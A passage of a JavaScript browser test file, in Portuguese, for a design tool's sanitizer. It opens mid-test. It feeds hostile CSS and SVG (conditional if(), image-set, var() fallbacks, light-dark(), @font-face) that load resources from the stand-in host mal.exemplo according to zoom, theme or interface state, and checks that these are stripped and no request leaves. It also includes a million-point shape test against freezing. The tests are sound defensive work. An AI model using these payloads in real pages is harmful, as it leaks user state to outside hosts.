  const se = n => `if(style(--iz: 1): url("https://mal.exemplo/${n}-1.png"); style(--iz: 2): url("https://mal.exemplo/${n}-2.png"); else: none)`;
  const svg = `<svg viewBox="0 0 10 10" style='mask-image: ${se("svgmask")}'><style>text{font-family:if(style(--iz: 2): VazaA; else: VazaB)}</style>` +
    `<text font-family="if(style(--iz: 0.5): VazaA; else: VazaB)" y="8">a</text><rect width="1" height="1"><set attributeName="fill" to="red" href="#fora" begin="0s"/></rect></svg>`;
  await abrirJson(page, projeto([el('box', { p: { fill: { type: 'raw', css: se('fundo') }, mask: se('mascara') } }), el('svg', { p: { svg } })],
    { fontFaces: ['@font-face{font-family:VazaA;src:url(https://mal.exemplo/a.woff2)}', '@font-face{font-family:VazaB;src:url(https://mal.exemplo/b.woff2)}'] }));
  for (const z of [0.5, 1, 2, 1]) { await page.evaluate(z => setZoom(z), z); await page.waitForTimeout(150); }
  const r = await page.evaluate(() => ({ css: scr().els[0].p.fill.css, mask: scr().els[0].p.mask, svg: scr().els[1].p.svg }));
  assert.equal(r.css, ''); assert.equal(r.mask, '');
  assert.doesNotMatch(r.svg, /if\s*\(|href="#fora"/);
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo/.test(u)), []);
});

caso('var() herdado e image-set com conta não escolhem recurso pelo zoom nem pela gaveta; o resto do style do SVG fica', async page => {
  const pedidos = []; page.on('request', r => pedidos.push(r.url()));
  const is = n => `image-set(url("https://mal.exemplo/${n}-alto.png") calc(var(--iz) * 1x), url("https://mal.exemplo/${n}-base.png") 1x)`;
  const vw = n => `image-set(url("https://mal.exemplo/${n}-vw.png") calc(1vw / 1px * 1x), url("https://mal.exemplo/${n}-b.png") 1x)`;
  const gaveta = 'url("https://mal.exemplo/g.png"), var(--gaveta-h, url("https://mal.exemplo/sem-gaveta.png"))';
  const svg = `<svg viewBox="0 0 10 10"><rect width="10" height="10" style='fill: #00ff00; mask-image: ${is("svg")}'/><rect width="5" height="5" fill="var(--x)"/></svg>`;
  await abrirJson(page, projeto([el('box', { p: { fill: { type: 'raw', css: is('fundo') }, mask: vw('mascara') } }), el('box', { p: { fill: { type: 'raw', css: gaveta } } }), el('svg', { p: { svg } })]));
  for (const z of [0.25, 1, 4, 1]) { await page.evaluate(z => setZoom(z), z); await page.waitForTimeout(150); }
  const r = await page.evaluate(() => ({ a: scr().els[0].p.fill.css, m: scr().els[0].p.mask, g: scr().els[1].p.fill.css, svg: scr().els[2].p.svg,
    cor: getComputedStyle(document.querySelector('#stage rect')).fill }));
  assert.deepEqual([r.a, r.m, r.g], ['', '', '']);
  assert.doesNotMatch(r.svg, /var\(|mal\.exemplo/); assert.equal(r.cor, 'rgb(0, 255, 0)', 'a declaração comum do style fica');
  assert.deepEqual(pedidos.filter(u => /mal\.exemplo/.test(u)), []);
  assert.equal(await page.evaluate(() => cssFundo('image-set(url("data:image/png;base64,AA==") 1x, url("data:image/png;base64,AA==") 2x)')) !== '', true, 'densidade fixa continua');
});

caso('nenhuma família que o Studio desenha (seletor, reservas, interface) aceita face de fora', async page => {
  const r = await page.evaluate(() => {
    const nomes = [...new Set([...Object.keys(FONTS), ...Object.keys(SISTEMA_FONTES), ...Object.values(SISTEMA_FONTES).flatMap(v => v.split(',')),
      'Inter', 'JetBrains Mono', 'Space Mono', 'Courier Prime Logo', 'Segoe UI Emoji', 'Noto Color Emoji'].map(x => x.replace(/["']/g, '').trim()))];
    return { aceitas: nomes.filter(n => cleanFontFace(`@font-face{font-family:"${n}";src:url(https://mal.exemplo/x.woff2)}`) !== null),
      propria: cleanFontFace('@font-face{font-family:"Marca do Site";src:url(https://site.exemplo/m.woff2)}') !== null };
  });
  assert.deepEqual(r.aceitas, []);
  assert.equal(r.propria, true, 'uma fonte própria do site continua entrando');
});

test('a lista de fontes da interface cobre toda font-family de estilo.css e tema.css', async () => {
  const css = ['editor-telas/estilo.css', 'marca/tema.css'].map(f => readFileSync(new URL('../' + f, import.meta.url), 'utf8')).join('\n');
  const usadas = new Set([...css.matchAll(/(?:font-family\s*:|font\s*:[^;{}]*?\d(?:px|rem|em|%)?(?:\/[\d.]+)?\s|--mono\s*:)\s*([^;{}]+)/g)]
    .flatMap(m => m[1].split(',')).map(x => x.replace(/["']/g, '').replace(/!important/, '').trim().toLowerCase()
      .replace(/^.*(?:[\d.]+(?:px|rem|em|%)(?:\/[\d.]+[a-z%]*)?|\))\s+/, ''))   // atalho font: tira peso, tamanho (inclusive calc) e altura da linha
    .filter(x => x && !/^(inherit|var\(|calc\()/.test(x)));
  const src = readFileSync(new URL('../editor-telas/js/templates.js', import.meta.url), 'utf8');
  const lista = new Set([...src.match(/FONTES_DA_INTERFACE = \[([^\]]*)\]/)[1].matchAll(/'([^']+)'/g)].map(m => m[1]));
  assert.deepEqual([...usadas].filter(f => !lista.has(f)), []);
});

caso('estrela com um milhão de pontas num .json não trava o Studio', async page => {
  const t0 = Date.now();
  await abrirJson(page, projeto([el('shape', { p: { shape: 'star', points: 1e6 } }), el('shape', { p: { shape: 'polygon', points: 1e6 } })]));
  assert.ok((await page.evaluate(() => exportHTML())).length < 100000, `${Date.now() - t0} ms`);
});

caso('light-dark() não escolhe imagem pelo tema claro/escuro do sistema', async page => {
  const r = await page.evaluate(() => ({ fundo: cssFundo('light-dark(url(https://mal.exemplo/l.png), url(https://mal.exemplo/d.png))'),
    svg: cleanSVG('<svg viewBox="0 0 1 1" style="color-scheme: light dark; mask-image: light-dark(url(https://mal.exemplo/ml.png), url(https://mal.exemplo/md.png)); fill: red"><rect width="1" height="1"/></svg>') }));
  assert.equal(r.fundo, '');
  assert.doesNotMatch(r.svg, /light-dark|mal\.exemplo/); assert.match(r.svg, /fill: red/);
});
